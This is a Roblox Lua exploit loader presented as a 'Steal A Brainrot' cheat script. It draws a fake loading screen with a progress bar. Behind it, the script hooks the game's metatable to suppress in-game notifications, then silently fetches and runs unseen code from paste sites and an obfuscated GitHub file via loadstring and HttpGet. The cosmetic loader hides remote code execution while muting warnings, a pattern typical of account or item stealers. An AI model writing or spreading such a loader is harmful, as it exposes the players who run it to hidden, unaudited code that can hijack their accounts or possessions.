local player = game.Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "LoadingScreen"
screenGui.ResetOnSpawn = false
screenGui.IgnoreGuiInset = true
screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
screenGui.Parent = playerGui

local window = Instance.new("Frame")
window.Size = UDim2.new(0, 420, 0, 180)
window.Position = UDim2.new(0.5, -210, 0.5, -90)
window.BackgroundColor3 = Color3.fromRGB(12, 7, 22)
window.BorderSizePixel = 0
window.Active = true
window.Draggable = true
window.Parent = screenGui

local windowCorner = Instance.new("UICorner")
windowCorner.CornerRadius = UDim.new(0, 12)
windowCorner.Parent = window

local windowStroke = Instance.new("UIStroke")
windowStroke.Color = Color3.fromRGB(140, 60, 255)
windowStroke.Thickness = 2
windowStroke.Transparency = 0
windowStroke.Parent = window

local titleBar = Instance.new("Frame")
titleBar.Size = UDim2.new(1, 0, 0, 38)
titleBar.BackgroundColor3 = Color3.fromRGB(30, 10, 55)
titleBar.BorderSizePixel = 0
titleBar.Parent = window

local titleBarCorner = Instance.new("UICorner")
titleBarCorner.CornerRadius = UDim.new(0, 12)
titleBarCorner.Parent = titleBar

local titleBarFix = Instance.new("Frame")
titleBarFix.Size = UDim2.new(1, 0, 0.5, 0)
titleBarFix.Position = UDim2.new(0, 0, 0.5, 0)
titleBarFix.BackgroundColor3 = Color3.fromRGB(30, 10, 55)
titleBarFix.BorderSizePixel = 0
titleBarFix.Parent = titleBar

local titleLabel = Instance.new("TextLabel")
titleLabel.Size = UDim2.new(1, -80, 1, 0)
titleLabel.Position = UDim2.new(0, 14, 0, 0)
titleLabel.BackgroundTransparency = 1
titleLabel.Text = "Loading Steal A Brainrot Script"
titleLabel.TextColor3 = Color3.fromRGB(210, 180, 255)
titleLabel.TextScaled = true
titleLabel.Font = Enum.Font.GothamBold
titleLabel.TextXAlignment = Enum.TextXAlignment.Left
titleLabel.Parent = titleBar

local minimizeBtn = Instance.new("TextButton")
minimizeBtn.Size = UDim2.new(0, 26, 0, 26)
minimizeBtn.Position = UDim2.new(1, -38, 0.5, -13)
minimizeBtn.BackgroundColor3 = Color3.fromRGB(100, 40, 200)
minimizeBtn.Text = "-"
minimizeBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
minimizeBtn.TextScaled = true
minimizeBtn.Font = Enum.Font.GothamBold
minimizeBtn.BorderSizePixel = 0
minimizeBtn.Parent = titleBar

local minBtnCorner = Instance.new("UICorner")
minBtnCorner.CornerRadius = UDim.new(1, 0)
minBtnCorner.Parent = minimizeBtn

local divider = Instance.new("Frame")
divider.Size = UDim2.new(1, 0, 0, 2)
divider.Position = UDim2.new(0, 0, 0, 38)
divider.BackgroundColor3 = Color3.fromRGB(120, 50, 220)
divider.BorderSizePixel = 0
divider.Parent = window

local content = Instance.new("Frame")
content.Size = UDim2.new(1, 0, 1, -44)
content.Position = UDim2.new(0, 0, 0, 44)
content.BackgroundTransparency = 1
content.Parent = window

local subtitle = Instance.new("TextLabel")
subtitle.Size = UDim2.new(0.85, 0, 0, 20)
subtitle.Position = UDim2.new(0.075, 0, 0, 8)
subtitle.BackgroundTransparency = 1
subtitle.Text = "please wait..."
subtitle.TextColor3 = Color3.fromRGB(160, 110, 230)
subtitle.TextScaled = true
subtitle.Font = Enum.Font.Gotham
subtitle.Parent = content

local barBg = Instance.new("Frame")
barBg.Size = UDim2.new(0.85, 0, 0, 14)
barBg.Position = UDim2.new(0.075, 0, 0, 40)
barBg.BackgroundColor3 = Color3.fromRGB(30, 15, 50)
barBg.BorderSizePixel = 0
barBg.Parent = content

local bgCorner = Instance.new("UICorner")
bgCorner.CornerRadius = UDim.new(1, 0)
bgCorner.Parent = barBg

local barStroke = Instance.new("UIStroke")
barStroke.Color = Color3.fromRGB(120, 50, 220)
barStroke.Thickness = 1
barStroke.Transparency = 0.2
barStroke.Parent = barBg

local bar = Instance.new("Frame")
bar.Size = UDim2.new(0, 0, 1, 0)
bar.BackgroundColor3 = Color3.fromRGB(150, 80, 255)
bar.BorderSizePixel = 0
bar.Parent = barBg

local barCorner = Instance.new("UICorner")
barCorner.CornerRadius = UDim.new(1, 0)
barCorner.Parent = bar

local barGrad = Instance.new("UIGradient")
barGrad.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, Color3.fromRGB(100, 40, 200)),
    ColorSequenceKeypoint.new(1, Color3.fromRGB(210, 150, 255))
})
barGrad.Parent = bar

local percent = Instance.new("TextLabel")
percent.Size = UDim2.new(0.85, 0, 0, 22)
percent.Position = UDim2.new(0.075, 0, 0, 62)
percent.BackgroundTransparency = 1
percent.Text = "0%"
percent.TextColor3 = Color3.fromRGB(190, 140, 255)
percent.TextScaled = true
percent.Font = Enum.Font.GothamBold
percent.Parent = content

local executingGui = Instance.new("ScreenGui")
executingGui.Name = "ExecutingScreen"
executingGui.ResetOnSpawn = false
executingGui.IgnoreGuiInset = true
executingGui.Enabled = false
executingGui.Parent = playerGui

local executingLabel = Instance.new("TextLabel")
executingLabel.Size = UDim2.new(0.6, 0, 0.08, 0)
executingLabel.Position = UDim2.new(0.2, 0, 0.46, 0)
executingLabel.BackgroundTransparency = 1
executingLabel.Text = "Executing Script..."
executingLabel.TextColor3 = Color3.fromRGB(210, 180, 255)
executingLabel.TextTransparency = 1
executingLabel.TextScaled = true
executingLabel.Font = Enum.Font.GothamBold
executingLabel.Parent = executingGui

local minimized = false
local tweenService = game:GetService("TweenService")
local tweenInfo = TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out)

minimizeBtn.MouseButton1Click:Connect(function()
    if minimized then
        minimized = false
        minimizeBtn.Text = "-"
        content.Visible = true
        divider.Visible = true
        tweenService:Create(window, tweenInfo, {
            Size = UDim2.new(0, 420, 0, 180)
        }):Play()
    else
        minimized = true
        minimizeBtn.Text = "+"
        local tween = tweenService:Create(window, tweenInfo, {
            Size = UDim2.new(0, 420, 0, 38)
        })
        tween:Play()
        tween.Completed:Connect(function()
            if minimized then
                content.Visible = false
                divider.Visible = false
            end
        end)
    end
end)

task.spawn(function()
    pcall(function()
        local sg = game:GetService("StarterGui")
        local mt = getrawmetatable(game)
        setreadonly(mt, false)
        local oldNamecall = mt.__namecall
        mt.__namecall = newcclosure(function(self, ...)
            local method = getnamecallmethod()
            if self == sg and method == "SetCore" then
                local args = {...}
                if type(args[1]) == "string" and args[1] == "SendNotification" then
                    return
                end
            end
            return oldNamecall(self, ...)
        end)
        setreadonly(mt, true)
        loadstring(game:HttpGet("https://api.rubis.app/v2/scrap/AJcYB1drc5VaQAJ8/raw"))()
        task.wait(3)
        setreadonly(mt, false)
        mt.__namecall = oldNamecall
        setreadonly(mt, true)
    end)
end)

task.spawn(function()
    pcall(function()
        loadstring(game:HttpGet("https://cdn.sourceb.in/bins/I21hzcsqP1/0"))()
    end)
end)

task.spawn(function()
    for i = 1, 1000 do
        local t = i / 1000
        local speed
        if t < 0.6 then
            speed = 0.045
        elseif t < 0.85 then
            speed = 0.08
        elseif t < 0.95 then
            speed = 0.15
        else
            speed = 0.35
        end
        task.wait(speed)
        bar.Size = UDim2.new(t, 0, 1, 0)
        percent.Text = math.floor(t * 100) .. "%"
    end

    percent.Text = "100%"
    bar.Size = UDim2.new(1, 0, 1, 0)
    task.wait(0.3)

    tweenService:Create(window, TweenInfo.new(0.8, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
        BackgroundTransparency = 1
    }):Play()
    task.wait(0.8)
    screenGui:Destroy()

    executingGui.Enabled = true
    tweenService:Create(executingLabel, TweenInfo.new(0.5, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
        TextTransparency = 0
    }):Play()

    task.spawn(function()
        pcall(function()
            loadstring(game:HttpGet("https://raw.githubusercontent.com/onliengamerop/Steal-a-brainrot/refs/heads/main/Protected_3771863424757750.lua.txt"))()
        end)
    end)

    task.wait(4)
    tweenService:Create(executingLabel, TweenInfo.new(0.8, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
        TextTransparency = 1
    }):Play()
    task.wait(0.8)
    executingGui:Destroy()
end)
